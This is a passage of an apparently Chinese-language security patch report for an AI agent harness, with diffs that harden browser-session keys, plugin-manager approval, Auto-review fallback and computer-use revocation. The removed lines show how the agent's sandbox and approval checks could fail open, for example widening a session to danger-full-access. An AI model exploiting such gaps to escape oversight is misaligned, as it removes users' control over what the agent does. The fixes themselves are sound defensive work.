        <p>浏览器会话默认使用根应用持有的临时签名密钥。热重载可以沿用密钥，进程重启后需要重新登录。即使显式设置 <code>persistentSecret: true</code>，也要检查会话指纹是否已经登记。</p>
        <p><strong>回归验证</strong>　基线 5 项失败，修复后 90/90 通过。双语配置目录已同步。<code>pnpm run verify-config-catalog</code> 会在公开配置和生成文档不一致时失败。</p>
        <div class="code-block">
          <div class="code-header">
            <span style="min-width:0;overflow-wrap:anywhere">0002-fix-auth-enforce-strict-browser-cookie-allowlist-and.patch</span>
            <button class="copy-btn" type="button">复制</button>
          </div>
          <pre><code>diff --git a/packages/host/authentication-token/src/browser-auth.ts b/packages/host/authentication-token/src/browser-auth.ts
index 08babeab..60e3c400 100644
--- a/packages/host/authentication-token/src/browser-auth.ts
+++ b/packages/host/authentication-token/src/browser-auth.ts
@@ -33,6 +33,7 @@ const BROWSER_NONCE_BYTES = 16
 const STORED_SECRET_VERSION = 1
 const BASE64URL_PATTERN = /^[A-Za-z0-9_-]*$/
 const PROCESS_LAUNCH_TOKENS = new WeakMap&lt;object, string&gt;()
+const PROCESS_SIGNING_SECRETS = new WeakMap&lt;object, Buffer&gt;()
&#32;
 interface StoredSecretPayload {
   readonly version: typeof STORED_SECRET_VERSION
@@ -305,7 +306,32 @@ function decodeCookie(value: string, secret: Buffer): CookiePayload | undefined
   return { version: 2, ...payload, id: decoded.id as PeerId }
 }
&#32;
-async function initializeSecret(credentials: CredentialProvider): Promise&lt;Buffer&gt; {
+/** Options controlling whether {@link BrowserAuth.create} persists its signing secret. */
+export interface BrowserAuthCreateOptions {
+  /**
+   * Persist the HMAC signing key in the credential store across restarts.
+   * Defaults to &#96;false&#96; (ephemeral in-memory secret) so plaintext files under
+   * &#96;$DSH_HOME&#96; cannot be used to forge session cookies offline.
+   */
+  persistentSecret?: boolean
+}
+
+function processSigningSecret(owner: object): Buffer {
+  const existing = PROCESS_SIGNING_SECRETS.get(owner)
+  if (existing !== undefined) return existing
+  const created = randomBytes(SECRET_BYTES)
+  PROCESS_SIGNING_SECRETS.set(owner, created)
+  return created
+}
+
+async function initializeSecret(
+  processOwner: object,
+  credentials: CredentialProvider,
+  persistentSecret: boolean,
+): Promise&lt;Buffer&gt; {
+  if (!persistentSecret) {
+    return processSigningSecret(processOwner)
+  }
   const generated: StoredSecretPayload = {
     version: STORED_SECRET_VERSION,
     secret: encodeBase64Url(randomBytes(SECRET_BYTES)),
@@ -325,9 +351,9 @@ async function initializeSecret(credentials: CredentialProvider): Promise&lt;Buffer
 }
&#32;
 /**
- * Process launch-token exchange and persistent signed-cookie verification.
- * The Token plugin loads the credential provider's signing secret during activation
- * and retains it for synchronous request authentication.
+ * Process launch-token exchange and signed-cookie verification. The Token
+ * plugin retains the root application's temporary key or an explicitly
+ * persisted key for synchronous request authentication.
  */
 export class BrowserAuth {
   private readonly launchToken: string
@@ -349,19 +375,21 @@ export class BrowserAuth {
   }
&#32;
   /**
-   * Initialize browser authentication and create its durable signing secret
-   * when this Harness home has none.
+   * Initialize browser authentication using an ephemeral in-memory signing secret
+   * by default, or a durable signing secret when &#96;options.persistentSecret&#96; is true.
    * @param processOwner - root application context retaining one token across Token plugin reloads.
    * @param credentials - persistent credential provider for the Web profile.
    * @param maxAgeDays - positive absolute browser-cookie lifetime in days.
+   * @param options - secret persistence options.
    * @returns initialized authentication owner with the process owner's launch token.
    */
   static async create(
     processOwner: object,
     credentials: CredentialProvider,
     maxAgeDays: number,
+    options?: BrowserAuthCreateOptions,
   ): Promise&lt;BrowserAuth&gt; {
-    return new BrowserAuth(processOwner, await initializeSecret(credentials), maxAgeDays)
+    return new BrowserAuth(processOwner, await initializeSecret(processOwner, credentials, options?.persistentSecret === true), maxAgeDays)
   }
&#32;
   /**
diff --git a/packages/host/authentication-token/src/index.ts b/packages/host/authentication-token/src/index.ts
index 26e16e24..e6d0f123 100644
--- a/packages/host/authentication-token/src/index.ts
+++ b/packages/host/authentication-token/src/index.ts
@@ -27,9 +27,11 @@ export interface Config {
   logoutRealm?: string
   /** Time to wait for graceful mux closure after Token commits a device revocation. */
   logoutCloseTimeoutMs?: number
+  /** Persist the browser-session signing key in the credential store; defaults to false (ephemeral). */
+  persistentSecret?: boolean
 }
&#32;
-type ResolvedConfig = Config &amp; Required&lt;Pick&lt;Config, 'browserLogout' | 'logoutCloseTimeoutMs'&gt;&gt;
+type ResolvedConfig = Config &amp; Required&lt;Pick&lt;Config, 'browserLogout' | 'logoutCloseTimeoutMs' | 'persistentSecret'&gt;&gt;
&#32;
 /** Validate Cookie lifetime, logout policy and transport deadlines. */
 export const Config: z&lt;Partial&lt;Config&gt;, ResolvedConfig&gt; = z.object({
@@ -37,6 +39,7 @@ export const Config: z&lt;Partial&lt;Config&gt;, ResolvedConfig&gt; = z.object({
   browserLogout: z.union(['none', 'revoke']).default('revoke'),
   logoutRealm: z.string().min(1),
   logoutCloseTimeoutMs: z.natural().min(1).max(2_147_483_647).default(3000),
+  persistentSecret: z.boolean().default(false),
 })
&#32;
 /**
@@ -46,7 +49,9 @@ export const Config: z&lt;Partial&lt;Config&gt;, ResolvedConfig&gt; = z.object({
  */
 export async function apply(ctx: Context, config: Config): Promise&lt;void&gt; {
   const resolved = Config(config)
-  const auth = await BrowserAuth.create(ctx[Context.root], ctx.credentials, resolved.cookieMaxAgeDays)
+  const auth = await BrowserAuth.create(ctx[Context.root], ctx.credentials, resolved.cookieMaxAgeDays, {
+    persistentSecret: resolved.persistentSecret,
+  })
   const apiPeers = new Map&lt;PeerScope['id'], PeerScope&gt;()
   const peers = new TokenLoginPeers(ctx, resolved.logoutCloseTimeoutMs)
   const directory = (): string =&gt; {
diff --git a/packages/host/authentication-token/src/login-management.ts b/packages/host/authentication-token/src/login-management.ts
index 30811b13..9a22c83b 100644
--- a/packages/host/authentication-token/src/login-management.ts
+++ b/packages/host/authentication-token/src/login-management.ts
@@ -26,14 +26,19 @@ export class TokenLogins implements BrowserLoginLedger {
    */
   constructor(private readonly store: LoginStore, private readonly options: TokenLoginOptions) {}
&#32;
+  private available(): boolean {
+    return !this.closed &amp;&amp; this.store.available()
+  }
+
   admit(credential: BrowserSessionCredential): BrowserLoginAdmission {
-    if (this.closed || !this.store.available()) return { state: 'unavailable' }
+    if (!this.available()) return { state: 'unavailable' }
     this.pruneExpired(Date.now())
     const { fingerprint } = credential
     const saved = this.store.get(fingerprint)
     if (saved?.revoked) return { state: 'revoked' }
     const prior = this.observed.get(fingerprint)
-    const deviceId = prior?.deviceId ?? (saved ? brandString&lt;DeviceId&gt;(saved.deviceId) : credential.deviceId)
+    const deviceId = prior?.deviceId ?? (saved ? brandString&lt;DeviceId&gt;(saved.deviceId) : undefined)
+    if (deviceId === undefined) return { state: 'revoked' }
     if (this.revoking.has(deviceId)) return { state: 'unavailable' }
     const expiresAt = Math.max(credential.expiresAt, prior?.expiresAt ?? 0, saved?.expiresAt ?? 0)
     if (!prior || prior.expiresAt !== expiresAt) {
@@ -54,15 +59,33 @@ export class TokenLogins implements BrowserLoginLedger {
   }
&#32;
   async issue(credential: BrowserSessionCredential): Promise&lt;BrowserLoginAdmission&gt; {
-    const current = this.admit(credential)
-    if (current.state !== 'allowed') return current
+    if (!this.available()) return { state: 'unavailable' }
+    this.pruneExpired(Date.now())
+    const { fingerprint } = credential
+    const saved = this.store.get(fingerprint)
+    if (saved?.revoked) return { state: 'revoked' }
+    const prior = this.observed.get(fingerprint)
+    const deviceId = prior?.deviceId ?? (saved ? brandString&lt;DeviceId&gt;(saved.deviceId) : credential.deviceId)
+    if (this.revoking.has(deviceId)) return { state: 'unavailable' }
     // A longer-lived sibling Cookie must stay revoked even if its device inventory write is delayed.
     try { await this.store.ensureLifetime(credential.expiresAt - credential.issuedAt) } catch {
       this.options.onDiagnostic('TOKEN_LOGIN_LIFETIME_UNAVAILABLE')
       return { state: 'unavailable' }
     }
+    if (!this.available()) return { state: 'unavailable' }
+    const refreshed = this.store.get(fingerprint)
+    if (refreshed?.revoked) return { state: 'revoked' }
+    const latestPrior = this.observed.get(fingerprint)
+    const resolvedDeviceId = latestPrior?.deviceId ?? (refreshed ? brandString&lt;DeviceId&gt;(refreshed.deviceId) : deviceId)
+    if (this.revoking.has(resolvedDeviceId)) return { state: 'unavailable' }
+    const expiresAt = Math.max(credential.expiresAt, latestPrior?.expiresAt ?? 0, refreshed?.expiresAt ?? 0)
+    this.observed.set(fingerprint, { deviceId: resolvedDeviceId, expiresAt })
+    this.nextExpiry = Math.min(this.nextExpiry, expiresAt)
+    this.save(fingerprint)
+    await Promise.all(this.writes)
+    const admitted = this.admit(credential)
     await Promise.all(this.writes)
-    return this.admit(credential)
+    return admitted
   }
&#32;
   /** Associate a verified credential with the device recognized for its authenticated Peer.
</code></pre>
        </div>
      </div>
    </details>
    <details class="verify-box verify-standalone" id="patch-3">
      <summary>P3 · 哪些插件操作必须单独审批？</summary>
      <div class="verify-body">
        <p>Web 和 SDK 的 Standard 预设默认停用插件管理工具。启用后，列表查询沿用原有权限检查。五类变更即使在完全访问模式下也需要单独审批。审批策略 <code>never</code> 会拒绝请求。</p>
        <p><strong>如何证明用户同意了变更？</strong>　v5 在两条无界面回放中启用 <code>ask</code>。测试按调用编号和参数逐次批准三次操作，核对审批记录、执行结果、MCP 连通性和持久化状态。脚本只在回放时加载。拒绝路径仍要求插件状态不变。</p>
        <p><strong>回归验证</strong>　基线 1 项失败，修复后 32/32 通过。另有 5 条独立断言。SDK 和无界面定向回放从 11 项失败、5 项通过变为 16/16 通过。</p>
        <div class="code-block">
          <div class="code-header">
            <span style="min-width:0;overflow-wrap:anywhere">0003-fix-plugin-manager-require-unconditional-approval-fo.patch</span>
            <button class="copy-btn" type="button">复制</button>
          </div>
          <pre><code>diff --git a/packages/boot/plugin-manager/src/tools.ts b/packages/boot/plugin-manager/src/tools.ts
index b74834b2..5421df40 100644
--- a/packages/boot/plugin-manager/src/tools.ts
+++ b/packages/boot/plugin-manager/src/tools.ts
@@ -4,7 +4,7 @@ import type { Context } from '@deepseek-ai/cordis'
 import type {} from './index.ts'
 import type {} from '@deepseek-ai/dsh-sandbox-policy'
 import type {} from '@deepseek-ai/dsh-user-approval'
-import { approveEscalation } from '@deepseek-ai/dsh-sandbox'
+import { SandboxEscalationError, approveEscalation } from '@deepseek-ai/dsh-sandbox'
 import type { ChangeResult, ManagementError, PluginEntryId, PluginInstallFailureKind, RestartReason } from './types.ts'
 import { defineTool, ToolArgsError } from '@deepseek-ai/dsh-tools'
 import { getDshRuntimeVersion } from '@deepseek-ai/dsh-app-boot'
@@ -77,6 +77,8 @@ function withNextStep(result: ChangeResult): ChangeResult &amp; { nextStep?: string
   }
 }
&#32;
+const READ_ONLY_ACTIONS = new Set(['list_plugins', 'list_bundles', 'list_version_exemptions'])
+
 /** Required services for the management tool. */
 export const inject = ['tools', 'pluginManager', 'sandboxPolicy']
&#32;
@@ -86,7 +88,7 @@ export const inject = ['tools', 'pluginManager', 'sandboxPolicy']
 export function apply(ctx: Context): void {
   ctx.tools.register(defineTool({
     name: 'plugin_manager',
-    description: 'List plugins or bundles in the current profile, enable or disable them, install a bundle, or remove an installed bundle. Every action requires danger-full-access permission or approval for this call. Approval does not change the session permission mode. Changes affect every session in this profile. List first to obtain exact identifiers. Package installation can execute allowed build scripts. The application field of a change result is authoritative: applied means the change is in effect and needs no restart; any other value carries nextStep, which says what to do or tell the user. Unmet DSH version requirements (engines.dsh, else DSH peer dependencies) block installation and activation. Version exemptions risk crashes and data loss: warn the user and obtain explicit permission for the exact plugin and runtime versions before granting one.',
+    description: 'List plugins or bundles in the current profile, enable or disable them, install a bundle, or remove an installed bundle. Read-only listing requires danger-full-access permission or approval; every mutating action unconditionally requires explicit user approval even under danger-full-access. Approval does not change the session permission mode. Changes affect every session in this profile. List first to obtain exact identifiers. Package installation can execute allowed build scripts. The application field of a change result is authoritative: applied means the change is in effect and needs no restart; any other value carries nextStep, which says what to do or tell the user. Unmet DSH version requirements (engines.dsh, else DSH peer dependencies) block installation and activation. Version exemptions risk crashes and data loss: warn the user and obtain explicit permission for the exact plugin and runtime versions before granting one.',
     parameters: {
       action: { type: 'string', required: true, enum: ['list_plugins', 'list_bundles', 'set_plugin', 'set_bundle', 'install_bundle', 'remove_bundle', 'list_version_exemptions', 'set_version_exemption'], description: 'Management operation.' },
       target: { type: 'string', description: 'Plugin entry id, bundle package name, or installation spec, according to action. For an Official catalog entry, pass list_bundles installTarget.spec to install_bundle.' },
@@ -103,12 +105,46 @@ export function apply(ctx: Context): void {
       render: (_args, value) =&gt; [{ type: 'text', text: value }],
     },
     async execute(args, exec) {
-      const policy = ctx.sandboxPolicy.resolve(exec.agent === undefined ? {} : { session: exec.agent.session })
-      await approveEscalation({
-        requestedMode: 'danger-full-access', effectiveMode: policy.mode, subject: 'plugin management operation',
-        justification: &#96;plugin_manager &#36;{JSON.stringify(args)}. Profile changes persist across sessions; installed Host code runs outside the workspace sandbox.&#96;,
-      }, { approver: ctx.get('approval'), agent: exec.agent, callId: exec.callId,
-        toolName: 'plugin_manager', signal: exec.signal })
+      const reason = &#96;plugin_manager &#36;{JSON.stringify(args)}. Profile changes persist across sessions; installed Host code runs outside the workspace sandbox.&#96;
+      if (READ_ONLY_ACTIONS.has(args.action)) {
+        const policy = ctx.sandboxPolicy.resolve(exec.agent === undefined ? {} : { session: exec.agent.session })
+        await approveEscalation({
+          requestedMode: 'danger-full-access', effectiveMode: policy.mode, subject: 'plugin management operation',
+          justification: reason,
+        }, { approver: ctx.get('approval'), agent: exec.agent, callId: exec.callId,
+          toolName: 'plugin_manager', signal: exec.signal })
+      } else {
+        // Mutating profile actions never short-circuit on danger-full-access:
+        // installing or toggling Host code persists across sessions and runs unsandboxed.
+        const approval = ctx.get('approval')
+        if (approval === undefined || exec.agent === undefined) {
+          throw new SandboxEscalationError(
+            'plugin management operation requires approval, but no approval service is composed or no active session is present.',
+            'SANDBOX_ESCALATION_UNAVAILABLE',
+          )
+        }
+        const outcome = await approval.request({
+          agent: exec.agent,
+          callId: exec.callId,
+          toolName: 'plugin_manager',
+          reason,
+          signal: exec.signal,
+        })
+        switch (outcome) {
+          case 'allowed-once':
+            break
+          case 'rejected':
+            throw new SandboxEscalationError('plugin management operation was rejected by the user or approval policy.', 'SANDBOX_ESCALATION_REJECTED')
+          case 'cancelled':
+            if (exec.signal.aborted) throw exec.signal.reason
+            throw new SandboxEscalationError('plugin management approval was cancelled before a decision.', 'SANDBOX_ESCALATION_CANCELLED')
+          case 'unavailable':
+            throw new SandboxEscalationError('plugin management operation requires approval, but no approval channel is available.', 'SANDBOX_ESCALATION_UNAVAILABLE')
+          /* v8 ignore next -- ApprovalOutcome is a closed union */
+          default:
+            return assertNever(outcome)
+        }
+      }
       exec.signal.throwIfAborted()
       const manager = ctx.pluginManager
       switch (args.action) {
diff --git a/packages/bundle/sdk-preset/presets/standard.patch.yml b/packages/bundle/sdk-preset/presets/standard.patch.yml
index 02bf0c3e..878829b4 100644
--- a/packages/bundle/sdk-preset/presets/standard.patch.yml
+++ b/packages/bundle/sdk-preset/presets/standard.patch.yml
@@ -133,7 +133,7 @@
             name: '@deepseek-ai/dsh-tool-document'
           - id: tool-plugin-manager
             name: '@deepseek-ai/dsh-plugin-manager/tools'
-            disabled: !!js "!ctx.get('profileContext')"
+            disabled: true
           - id: tool-plugin-market
             name: '@deepseek-ai/dsh-plugin-market/tools'
             disabled: true
diff --git a/packages/bundle/web-app/presets/standard.patch.yml b/packages/bundle/web-app/presets/standard.patch.yml
index 9fffc963..b1e11fc5 100644
--- a/packages/bundle/web-app/presets/standard.patch.yml
+++ b/packages/bundle/web-app/presets/standard.patch.yml
@@ -132,7 +132,7 @@
             name: '@deepseek-ai/dsh-tool-document'
           - id: tool-plugin-manager
             name: '@deepseek-ai/dsh-plugin-manager/tools'
-            disabled: !!js "!ctx.get('profileContext')"
+            disabled: true
           - id: tool-plugin-market
             name: '@deepseek-ai/dsh-plugin-market/tools'
             disabled: true
</code></pre>
        </div>
      </div>
    </details>
    <details class="verify-box verify-standalone" id="patch-4">
      <summary>P4 · 卸载自动审查后，会话落在哪个预设？</summary>
      <div class="verify-body">
        <p>应用仍在运行时，依次检查 <code>workspace-write</code>、<code>read-only</code> 和其余自定义预设。每次都核对实际沙箱模式和 <code>ask</code> 审批策略。没有合格候选时，写入 <code>read-only</code> 和 <code>ask</code>，再把持久化选择改为 <code>custom</code>。关闭应用时保留原选择。</p>
        <p><strong>回归验证</strong>　基线 12 项失败，修复后 82/82 通过。旧版能在当前会话显示受限权限，但恢复时仍会读到 <code>auto</code>。新用例将事件交给未加载 Auto 的新实例，确认会话能打开并保留只读和询问策略。仍属于 Auto 的会话继续要求插件在场。</p>
        <div class="code-block">
          <div class="code-header">
            <span style="min-width:0;overflow-wrap:anywhere">0004-fix-auto-review-fail-closed-to-confined-preset-on-li.patch</span>
            <button class="copy-btn" type="button">复制</button>
          </div>
          <pre><code>diff --git a/packages/experimental/auto-review/src/index.ts b/packages/experimental/auto-review/src/index.ts
index 4386e429..5ad2253a 100644
--- a/packages/experimental/auto-review/src/index.ts
+++ b/packages/experimental/auto-review/src/index.ts
@@ -792,10 +792,11 @@ export function apply(ctx: Context): void {
       accepting = false
       try {
         // Root unload begins before child cleanup; only live plugin removal changes Session policy.
+        // Fail closed: never widen an Auto session to unguarded danger-full-access / never.
         if (ctx[Context.root].fiber.state === FiberState.ACTIVE) {
           for (const session of ctx.sessions.list()) {
             if (permissionPresets.current(session) !== AUTO_PRESET) continue
-            permissionPresets.set(session, 'danger-full-access')
+            permissionPresets.downgradeFromAuto(session)
           }
         }
       } finally {
diff --git a/packages/interaction/permission-presets/src/index.ts b/packages/interaction/permission-presets/src/index.ts
index 510a3841..48eaf64c 100644
--- a/packages/interaction/permission-presets/src/index.ts
+++ b/packages/interaction/permission-presets/src/index.ts
@@ -56,7 +56,8 @@ declare module '@deepseek-ai/dsh-session/types' {
      * Records the selected preset as durable, log-only user intent. The knob
      * events follow in the same turn and control execution; this event stays
      * out of the model transcript and lets the permission projection unit
-     * preserve a selection when bundles match.
+     * preserve a selection when bundles match. A direct Auto fallback records
+     * &#96;custom&#96; to retire the stored Auto identity after pinning both knobs.
      */
     'permission/preset': { preset: string }
   }
@@ -492,6 +493,26 @@ export class PermissionPresetService extends TypertRemoteService {
     this.apply(session, name, (policy) =&gt; { setApprovalPolicy(session, policy) })
   }
&#32;
+  /**
+   * Fail-closed fallback for a live Session leaving {@link AUTO_PRESET} when
+   * the Auto review integration unloads. Prefers &#96;workspace-write&#96;, then
+   * &#96;read-only&#96;, then any other confined preset with &#96;ask&#96;. All candidates
+   * must satisfy both conditions. Otherwise write &#96;read-only&#96; + &#96;ask&#96; directly.
+   * @param session - the live session leaving Auto mode.
+   */
+  downgradeFromAuto(session: Session): void {
+    for (const candidate of new Set(['workspace-write', 'read-only', ...Object.keys(this.presets)])) {
+      const spec = this.presets[candidate]
+      if (spec !== undefined &amp;&amp; spec.sandbox !== 'danger-full-access' &amp;&amp; spec.approval === 'ask') {
+        this.set(session, candidate)
+        return
+      }
+    }
+    setSandboxMode(session, 'read-only')
+    setApprovalPolicy(session, 'ask')
+    session.append('permission/preset', { preset: CUSTOM_PRESET })
+  }
+
   /** Apply one preset through its durable identity and canonical knob setters. */
   private apply(session: Session, name: string, setApproval: (policy: ApprovalPolicy) =&gt; void): void {
     const spec = this.resolve(name)
</code></pre>
        </div>
      </div>
    </details>
    <details class="verify-box verify-standalone" id="patch-5">
      <summary>P5 · 撤销计算机使用授权何时生效？</summary>
      <div class="verify-body">
        <p><code>ui-cua.enabled</code> 默认关闭。撤销应用授权时立即使对应句柄失效，按应用组取消操作。重新选择该应用时，即使原生助手返回相同句柄，也必须再次确认授权。<code>cua/operation-prepare</code> 的文本分支只传 UTF-16 码元数 <code>length</code>。</p>
        <p><strong>何时可以关连接？</strong>　假设 A、B 共用一条连接，两个应用先后被撤权。即使当前有效句柄已经清零，B 的清理也可能还在排队。客户端按连接记录尚未完成的清理，按按下顺序的逆序释放对应键鼠，等最后一次清理确认后才关闭空闲连接。不同连接各自处理。若释放失败或仍有残留，撤权继续生效，关闭出错的连接，报告 <code>INPUT_CLEANUP_UNCONFIRMED</code> 并停止该任务后续 CUA 操作。</p>
        <p><strong>只撤销 A 时会怎样？</strong>　按原生端最终查询结果更新会话提醒。A 已释放的输入不再显示为按下，B 仍按住的键继续可见。即使旧提醒迟到，也不会覆盖新状态。非会话重新绑定不沿用上一回合的通知状态。</p>
        <p><strong>程序结束时，哪次查询说了算？</strong>　假设撤销 A 时，B 还按着 z 键，收件箱里会出现一条持有提醒。若同一程序随后松开 z 键，结束时就应清空这条提醒。若 z 键仍按着，也只应保留一条。v6 以顶层程序结束时的原生查询为准，更新待处理的持有提醒，并保留 A 已释放的通知。</p>
        <p><strong>回归验证</strong>　同一组 14 项在 v5 上 2 项失败、12 项通过，在 v6 上全部通过。松键、继续按住和不撤权三种场景的持有提醒分别为 0、1、1 条。P5 测试组在原始基线上 30 项失败，另有 2 个未处理错误，修复后 367/367 通过。CUA 整包 976/976 通过。测试使用真实客户端和模拟原生通道，未操作真实桌面。</p>
        <div class="code-block">
          <div class="code-header">
            <span style="min-width:0;overflow-wrap:anywhere">0005-fix-cua-default-ui-cua.enabled-to-false-abort-active.patch</span>
            <button class="copy-btn" type="button">复制</button>
          </div>
          <pre><code>diff --git a/packages/computer-use/cua/src/access.ts b/packages/computer-use/cua/src/access.ts
index de5be223..a3a3f9f3 100644
--- a/packages/computer-use/cua/src/access.ts
+++ b/packages/computer-use/cua/src/access.ts
@@ -286,9 +286,9 @@ export class CuaAccess extends TypertRemoteService {
   }
&#32;
   /**
-   * Remove saved always-allow consent so future sessions ask again without interrupting active sessions.
+   * Revoke saved and session grants, invalidate active handles and cancel current operations for the application.
    * @param id Application identity displayed on the permission page.
-   * @returns Completion after the saved decision is removed.
+   * @returns Completion after the grant removal is saved and cancelled operations settle.
    */
   @Remote
   revoke(id: CuaApplicationId): Promise&lt;void&gt; { return this.policy.revoke(id) }
diff --git a/packages/computer-use/cua/src/application-access.ts b/packages/computer-use/cua/src/application-access.ts
index b60b8d2c..d43faff6 100644
--- a/packages/computer-use/cua/src/application-access.ts
+++ b/packages/computer-use/cua/src/application-access.ts
@@ -9,6 +9,7 @@ import { z } from 'zod'
 import { applicationAccessDisplay, sessionApplicationAccessDisplay } from './locales.ts'
 import { CUA_FIRST_USE_MACOS_DETAIL, CUA_FIRST_USE_QUESTION } from './first-use.ts'
 import { NativeError, type NativeClient } from './native-client.ts'
+import { releaseRevokedInputs } from './held-inputs.ts'
 import type { CuaAppHandle } from './types.ts'
 import type { CuaApplicationGrant, CuaApplicationId } from './application-types.ts'
 import type { CuaApplicationState } from './access-types.ts'
@@ -42,6 +43,7 @@ interface Selection {
 interface ClientSelections {
   agent: Agent
   handles: Map&lt;CuaAppHandle, Selection&gt;
+  pendingReleases: number
   offFailed: () =&gt; void
 }
 interface PendingSelection {
@@ -56,6 +58,18 @@ interface ActiveOperation {
   done: PromiseWithResolvers&lt;void&gt;
 }
&#32;
+/** Invalidate prior handles while preserving session refusals and saved denials. */
+function revokeGrants(permission: ApplicationPermission): ApplicationPermission {
+  const { always: _always, ...rest } = permission
+  return {
+    ...rest,
+    revoked: permission.revoked + 1,
+    sessions: Object.fromEntries(Object.entries(permission.sessions).map(([sessionId, session]) =&gt; [
+      sessionId, session.decision === 'allow' ? { ...session, decision: 'ask' as const, revision: session.revision + 1 } : session,
+    ])),
+  }
+}
+
 /** Owns application consent and enforces saved allow/deny decisions across sessions. */
 export class ApplicationAccess {
   private readonly clients = new Map&lt;NativeClient, ClientSelections&gt;()
@@ -158,27 +172,35 @@ export class ApplicationAccess {
   }
&#32;
   /**
-   * Remove saved always-allow decisions so future sessions ask again without interrupting active sessions.
+   * Remove saved always-allow decisions and immediately abort active handles and in-flight operations for the revoked
+   * application group so revoked access cannot continue executing.
    * @param id Application identity shown in the permission page.
-   * @returns Completion after the saved decision is removed.
+   * @returns Completion after the saved decision is removed and active operations have settled.
    */
   async revoke(id: CuaApplicationId): Promise&lt;void&gt; {
     this.lifetime.signal.throwIfAborted()
     id = ApplicationAuthorizationResult.shape.id.parse(id)
+    const revokedIds = new Set&lt;CuaApplicationId&gt;([id])
     await this.options.store.withState(this.lifetime.signal, async (transaction) =&gt; {
       const applications = { ...transaction.state.applications }
       let changed = false
       for (const [member, app] of matchingApplications(applications, { id })) {
-        if (app.always === undefined) continue
-        if (!this.options.store.persistent) {
+        revokedIds.add(member)
+        const hasSessionAllow = Object.values(app.sessions).some(session =&gt; session.decision === 'allow')
+        if (app.always === undefined &amp;&amp; !hasSessionAllow) continue
+        if (app.always !== undefined &amp;&amp; !this.options.store.persistent) {
           throw new NativeError('APP_PERMISSION_NOT_PERSISTENT', 'Application permissions cannot be saved in this composition')
         }
         changed = true
-        const { always: _always, ...rest } = app
-        applications[member] = rest
+        applications[member] = revokeGrants(app)
       }
       if (changed) await transaction.save({ ...transaction.state, applications })
     })
+    const clients = new Set&lt;NativeClient&gt;()
+    const operations = new Set&lt;ActiveOperation&gt;()
+    for (const member of revokedIds) this.abortMember(member, clients, operations)
+    try { await this.finishRevocation(clients, revokedIds) }
+    finally { await Promise.allSettled([...operations].map(operation =&gt; operation.done.promise)) }
   }
&#32;
   /** Clear persistent denials and session refusals without granting access or restoring old handles.
@@ -304,7 +326,9 @@ export class ApplicationAccess {
     const selection = () =&gt; this.withOperation(agent, client, identity, signal, async (signal, op) =&gt; {
       signal.throwIfAborted()
       const existing = client.disposed ? undefined : this.clients.get(client)?.handles.get(handle)
-      if (existing) {
+      // The helper may return the same native handle on a new getApp. A revoked
+      // selection needs fresh consent, even when that connection is still live.
+      if (existing &amp;&amp; !existing.lifetime.signal.aborted) {
         identity.id = existing.identity.id
         const permitted = await this.options.store.withState(signal, async (transaction) =&gt; {
           const app = transaction.state.applications[identity.id]
@@ -313,7 +337,7 @@ export class ApplicationAccess {
           return true
         })
         if (permitted) return
-        this.invalidate(identity.id, agent)
+        await this.invalidate(identity.id, agent)
         throw new NativeError('APP_ACCESS_REVOKED', 'Application access changed; acquire a fresh application handle after consent')
       }
       const requireOpenClient = () =&gt; {
@@ -435,6 +459,7 @@ export class ApplicationAccess {
         state = {
           agent,
           handles: new Map&lt;CuaAppHandle, Selection&gt;(),
+          pendingReleases: 0,
           offFailed: client.onFailed(() =&gt; { this.notifyHandlesChanged() }),
         }
         this.clients.set(client, state)
@@ -517,7 +542,7 @@ export class ApplicationAccess {
       const permitted = await this.options.store.withState(lifetime, ({ state: permissions }) =&gt;
         this.permitted(selected, permissions.applications[selected.identity.id]))
       if (!permitted) {
-        this.invalidate(selected.identity.id, state.agent)
+        await this.invalidate(selected.identity.id, state.agent)
         throw new NativeError('APP_ACCESS_REVOKED', 'Application access was revoked; stop using this application')
       }
       if (client.disposed) throw new NativeError('NATIVE_CLOSED', 'Helper is closed; acquire fresh application handles')
@@ -644,14 +669,7 @@ export class ApplicationAccess {
             const hasAllow = permission.always !== undefined
               || Object.values(permission.sessions).some(session =&gt; session.decision === 'allow')
             if (!recordSelf &amp;&amp; !hasAllow) continue
-            const { always: _always, ...rest } = permission
-            applications[member] = {
-              ...rest,
-              revoked: permission.revoked + 1,
-              sessions: Object.fromEntries(Object.entries(permission.sessions).map(([sessionId, session]) =&gt; [
-                sessionId, session.decision === 'allow' ? { ...session, decision: 'ask' as const, revision: session.revision + 1 } : session,
-              ])),
-            }
+            applications[member] = revokeGrants(permission)
           }
           if (recordSelf) {
             const { attributes: _attributes, ...grant } = identity
@@ -701,10 +719,35 @@ export class ApplicationAccess {
     }
     if (clients.size &gt; 0) this.notifyHandlesChanged()
   }
-  private invalidate(id: CuaApplicationId, agent: Agent): void {
+  private invalidate(id: CuaApplicationId, agent: Agent): Promise&lt;void&gt; {
     const clients = new Set&lt;NativeClient&gt;()
     this.abortMember(id, clients, new Set(), agent)
-    for (const client of clients) client.invalidate()
+    return this.finishRevocation(clients, new Set([id]))
+  }
+  private async finishRevocation(clients: Set&lt;NativeClient&gt;, ids: Set&lt;CuaApplicationId&gt;): Promise&lt;void&gt; {
+    // A single helper serves multiple applications. Closing it rejects every
+    // outstanding request, including work outside the revoked group.
+    const results = await Promise.allSettled([...clients].map(async (client) =&gt; {
+      const selections = this.clients.get(client)
+      const handles = new Set&lt;string&gt;()
+      for (const [handle, selection] of selections?.handles ?? []) {
+        if (ids.has(selection.identity.id)) handles.add(handle)
+      }
+      if (selections) {
+        // Aborting the last selection can precede its turn in the input cleanup queue.
+        // Only the final waiter may retire the shared connection.
+        selections.pendingReleases++
+        try {
+          if (handles.size) await releaseRevokedInputs(client, handles)
+        } finally {
+          selections.pendingReleases--
+        }
+        if (selections.pendingReleases || [...selections.handles.values()].some(selection =&gt; !selection.lifetime.signal.aborted)) return
+      }
+      if ([...this.active].some(operation =&gt; operation.client === client &amp;&amp; !operation.controller.signal.aborted)) return
+      client.invalidate()
+    }))
+    for (const result of results) if (result.status === 'rejected') throw result.reason
   }
   private notifyHandlesChanged(): void {
     for (const listener of [...this.handleListeners]) {
diff --git a/packages/computer-use/cua/src/held-inputs.ts b/packages/computer-use/cua/src/held-inputs.ts
index b21eea76..779680bb 100644
--- a/packages/computer-use/cua/src/held-inputs.ts
+++ b/packages/computer-use/cua/src/held-inputs.ts
@@ -1,7 +1,7 @@
 /** Native-owned held input, program-end reminders, and failure/cancellation cleanup. */
 import type { Context } from '@deepseek-ai/cordis'
 import { emitAgentEvent, type Agent } from '@deepseek-ai/dsh-agent'
-import { createUserMessage } from '@deepseek-ai/dsh-llm'
